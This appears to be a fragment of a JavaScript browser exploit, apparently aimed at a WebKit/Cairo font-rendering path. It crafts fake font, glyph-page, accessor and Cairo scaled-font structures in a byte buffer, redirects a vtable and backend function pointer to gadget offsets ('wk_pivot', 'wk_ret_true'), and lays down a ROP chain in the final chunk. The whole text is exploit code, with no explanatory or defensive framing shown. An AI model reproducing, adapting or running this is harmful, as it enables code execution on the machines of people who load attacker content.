//#region FakeFont
function writeFakeFont(bytes, moduleBase, chunkBase) {
  const LAYOUT = activeLayout();
  const OFFSETS = activeOffsets();
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const F = LAYOUT.objects.font;
  const P = LAYOUT.objects.glyphPage;
  const ACC = LAYOUT.objects.accessor;
  const B = LAYOUT.objects.ranges;
  const T = LAYOUT.objects.table;

  writeU64(bytes, F + 0x50, U + BigInt(LAYOUT.objects.sf));
  writeU32(bytes, F + 0x60, 0x41200000);
  writeU8(bytes, F + 0x64, 0);
  writeU64(bytes, F + 0x78, U + BigInt(T));
  writeU8(bytes, F + 0x80, 0);
  writeU8(bytes, F + 0xf8, 0);
  writeU16(bytes, F + 0x11a, 0);

  writeU32(bytes, P, 0x100);
  writeU64(bytes, P + 8, U + BigInt(F));
  writeU16(bytes, P + 0x10, LAYOUT.glyphValue);
  writeU16(bytes, P + 0x12, 0);
  writeU32(bytes, P + 0x30, 0);

  writeU64(bytes, ACC, BigInt(moduleBase) + BigInt(OFFSETS.vtable_trivial_font_accessor));
  writeU32(bytes, ACC + 8, 0x100);
  writeU64(bytes, ACC + 0x10, U + BigInt(F));

  writeU32(bytes, B, 0);
  writeU32(bytes, B + 4, 0x7fffffff);
  writeU64(bytes, B + 8, U + BigInt(ACC));

  writeU32(bytes, T - 16, 0);
  writeU32(bytes, T - 12, 2);
  writeU32(bytes, T - 8, 1);
  writeU32(bytes, T - 4, 2);
  writeU32(bytes, T, 2);
  writeU64(bytes, T + 8, U + BigInt(P));
  writeU32(bytes, T + 16, LAYOUT.triggerChar >> 4);
  writeU64(bytes, T + 24, U + BigInt(P));
}
//#endregion
//#region FakeCairo
function writeFakeCairo(bytes, moduleBase, chunkBase) {
  const LAYOUT = activeLayout();
  const OFFSETS = activeOffsets();
  const U = BigInt(chunkBase) + BigInt(LAYOUT.dataDelta);
  const SF = LAYOUT.objects.sf;
  const HT = LAYOUT.objects.hashTable;
  const BK = LAYOUT.objects.backend;

  writeU64(bytes, SF + 0x190, 0n);
  writeU64(bytes, SF + 0x198, U + BigInt(HT));
  writeU64(bytes, SF + 0x1a0, 0n);
  writeU32(bytes, SF + 0x1b0, 0);
  writeU32(bytes, SF + 0x1b4, 0);
  writeU64(bytes, SF + 0x1e0, U + BigInt(BK));
  writeU64(bytes, LAYOUT.objects.backendFn, BigInt(moduleBase) + BigInt(OFFSETS.wk_pivot));

  const cacheSlot = HT + ((LAYOUT.glyphValue & 0x1f) + 1) * 8;
  writeU64(bytes, HT, BigInt(moduleBase) + BigInt(OFFSETS.wk_ret_true));
  writeU64(bytes, cacheSlot, U + 0x1d4n);
  writeU64(bytes, 0x1d4, BigInt(LAYOUT.glyphValue));

}
//#endregion
//#region FinalChunk
function buildFinalChunkBytes(moduleBase, chunkBase, requestAddr) {
  const LAYOUT = activeLayout();
  const bytes = new Uint8Array(LAYOUT.chars);
  const { q } = buildRopQwords(moduleBase, chunkBase, requestAddr);
  for (let i = 0; i < q.length; i += 1) writeU64(bytes, LAYOUT.objects.sf + 8 * i, q[i]);
  writeFakeFont(bytes, moduleBase, chunkBase);
  writeFakeCairo(bytes, moduleBase, chunkBase);
  const off = LAYOUT.inlineRequestOffset;
  writeU32(bytes, off + REQUEST_MAGIC_OFFSET, REQUEST_MAGIC);
  writeU32(bytes, off + REQUEST_TAG_OFFSET, REQUEST_TAG);
  for (let i = 0; i < NOTIFY_TEXT.length; i += 1) bytes[off + REQUEST_TEXT_OFFSET + i] = NOTIFY_TEXT.charCodeAt(i) & 0x7f;
  bytes[off + REQUEST_TEXT_OFFSET + NOTIFY_TEXT.length] = 0;
  return bytes;
}

function finalTableBytes(chunkBase) {
  const LAYOUT = activeLayout();
  return buildTableBytes({
    buffer: BigInt(chunkBase) + BigInt(LAYOUT.dataDelta) + BigInt(LAYOUT.objects.ranges),
    cap: 2,
    size: 1,
  });
}
//#endregion
